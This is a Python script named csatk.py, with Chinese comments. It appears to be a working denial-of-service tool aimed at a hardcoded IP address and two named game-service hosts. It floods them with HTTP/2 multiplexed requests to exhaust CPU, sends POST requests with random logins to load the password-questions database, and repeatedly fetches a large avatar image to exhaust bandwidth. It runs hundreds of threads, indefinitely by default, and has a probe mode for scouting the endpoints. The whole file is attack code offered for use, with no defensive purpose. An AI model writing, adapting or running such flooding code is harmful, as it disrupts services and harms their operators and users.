#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
csatk.py —— 一体机（Cloud Shell / VPS / 手机 Termux 通用）

用法：
  python3 csatk.py --mode all
  python3 csatk.py --mode cpu --conns 20 --streams 200
  python3 csatk.py --mode db  --threads 300
  python3 csatk.py --mode probe           # 只探测，不打

三种模式：
  cpu   HTTP/2 多路复用打 /yfl/v1/launcher/bootstrap
  db    POST /rf4/passwd/questions 随机 login
  band  HTTP/2 打 /yfl/v1/avatar/1.png（107KB/次）
"""
import argparse
import json
import random
import socket
import ssl
import string
import threading
import time

TARGET = "34.92.105.115"
STOP = threading.Event()
LOCK = threading.Lock()
S = {"req": 0, "resp": 0, "err": 0, "bytes": 0}
T0 = time.time()


def tls(host, alpn=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    if alpn:
        ctx.set_alpn_protocols(alpn)
    raw = socket.create_connection((TARGET, 443), timeout=10)
    return ctx.wrap_socket(raw, server_hostname=host)


# ---------------- HTTP/2 批量 ----------------

def h2_batch(host, path, batch):
    import h2.config, h2.connection, h2.events
    sock = tls(host, ["h2"])
    if sock.selected_alpn_protocol() != "h2":
        sock.close()
        return
    conn = h2.connection.H2Connection(config=h2.config.H2Configuration(client_side=True))
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())
    sent = 0
    sid = 1
    for _ in range(batch):
        try:
            conn.send_headers(sid, [
                (":method", "GET"), (":authority", host), (":scheme", "https"),
                (":path", path), ("user-agent", "RF4Launcher/2.12.4")], end_stream=True)
        except Exception:
            break
        sid += 2
        sent += 1
    with LOCK:
        S["req"] += sent
    try:
        sock.sendall(conn.data_to_send())
    except Exception:
        sock.close()
        return
    got = 0
    byt = 0
    deadline = time.time() + 20
    sock.settimeout(3)
    while got < sent and time.time() < deadline and not STOP.is_set():
        try:
            data = sock.recv(65536)
        except socket.timeout:
            continue
        except Exception:
            break
        if not data:
            break
        byt += len(data)
        try:
            events = conn.receive_data(data)
        except Exception:
            break
        for ev in events:
            if isinstance(ev, h2.events.ResponseReceived):
                got += 1
        try:
            sock.sendall(conn.data_to_send())
        except Exception:
            break
    with LOCK:
        S["resp"] += got
        S["bytes"] += byt
    try:
        sock.close()
    except Exception:
        pass


def worker_h2(host, path, batch):
    while not STOP.is_set():
        try:
            h2_batch(host, path, batch)
        except Exception:
            with LOCK:
                S["err"] += 1
            time.sleep(0.3)


# ---------------- 数据库 ----------------

def worker_db(threads_host, threads_path):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    while not STOP.is_set():
        login = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
        body = json.dumps({"login": login}).encode()
        head = ("POST " + threads_path + " HTTP/1.1\r\nHost: " + threads_host +
                "\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/json\r\n"
                "Content-Length: " + str(len(body)) + "\r\nConnection: close\r\n\r\n").encode()
        try:
            raw = socket.create_connection((TARGET, 443), timeout=8)
            s = ctx.wrap_socket(raw, server_hostname=threads_host)
            s.sendall(head + body)
            n = 0
            while True:
                d = s.recv(8192)
                if not d:
                    break
                n += len(d)
                if n > 65536:
                    break
            s.close()
            with LOCK:
                S["req"] += 1
                S["resp"] += 1
                S["bytes"] += n
        except Exception:
            with LOCK:
                S["err"] += 1
            time.sleep(0.05)


def probe():
    for host, path, method, body in [
        ("game.yflnas.cn", "/yfl/v1/launcher/bootstrap", "GET", None),
        ("game.yflnas.cn", "/yfl/v1/avatar/1.png", "GET", None),
        ("tiandao.yflnas.cn", "/rf4/passwd/questions", "POST", {"login": "zz_probe"}),
    ]:
        t0 = time.time()
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            raw = socket.create_connection((TARGET, 443), timeout=25)
            s = ctx.wrap_socket(raw, server_hostname=host)
            b = json.dumps(body).encode() if body else b""
            h = method + " " + path + " HTTP/1.1\r\nHost: " + host + "\r\nConnection: close\r\n"
            if body:
                h += "Content-Type: application/json\r\n"
            h += "Content-Length: " + str(len(b)) + "\r\n\r\n"
            s.sendall(h.encode() + b)
            n = 0
            while True:
                d = s.recv(8192)
                if not d:
                    break
                n += len(d)
                if n > 200000:
                    break
            s.close()
            print("  %-28s %6.0fms  %7d 字节" % (path.split("/")[-1], (time.time() - t0) * 1000, n))
        except Exception as e:
            print("  %-28s ERR %s" % (path.split("/")[-1], str(e)[:40]))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", default="all", choices=["all", "cpu", "band", "db", "probe"])
    ap.add_argument("--conns", type=int, default=20, help="cpu/band 模式的连接数")
    ap.add_argument("--streams", type=int, default=200, help="每批流数")
    ap.add_argument("--threads", type=int, default=300, help="db 模式的线程数")
    ap.add_argument("--minutes", type=float, default=0, help="0=一直跑")
    a = ap.parse_args()

    if a.mode == "probe":
        probe()
        return

    print("=" * 60)
    print(" 目标 %s  模式 %s" % (TARGET, a.mode))
    print("=" * 60)

    groups = []
    if a.mode in ("all", "cpu"):
        groups.append(("cpu", a.conns))
    if a.mode in ("all", "band"):
        groups.append(("band", max(4, a.conns // 4)))
    if a.mode in ("all", "db"):
        groups.append(("db", a.threads))

    for kind, n in groups:
        for _ in range(n):
            if kind == "cpu":
                th = threading.Thread(target=worker_h2,
                                      args=("game.yflnas.cn", "/yfl/v1/launcher/bootstrap", a.streams),
                                      daemon=True)
            elif kind == "band":
                th = threading.Thread(target=worker_h2,
                                      args=("game.yflnas.cn", "/yfl/v1/avatar/1.png", max(20, a.streams // 4)),
                                      daemon=True)
            else:
                th = threading.Thread(target=worker_db,
                                      args=("tiandao.yflnas.cn", "/rf4/passwd/questions"),
                                      daemon=True)
            th.start()
        print("  %-5s 启动 %d 个" % (kind, n), flush=True)

    end = 0 if a.minutes <= 0 else time.time() + a.minutes * 60
    last = 0
    while not STOP.is_set():
        if end and time.time() > end:
            break
        time.sleep(10)
        with LOCK:
            r, p, e, b = S["req"], S["resp"], S["err"], S["bytes"]
        print("  [%5.0fs] req=%7d resp=%7d err=%5d rate=%6.0f/s egress=%.1fMB" %
              (time.time() - T0, r, p, e, (r - last) / 10.0, b / 1048576), flush=True)
        last = r
    STOP.set()
    print("结束：req=%d resp=%d err=%d" % (S["req"], S["resp"], S["err"]))


if __name__ == "__main__":
    main()
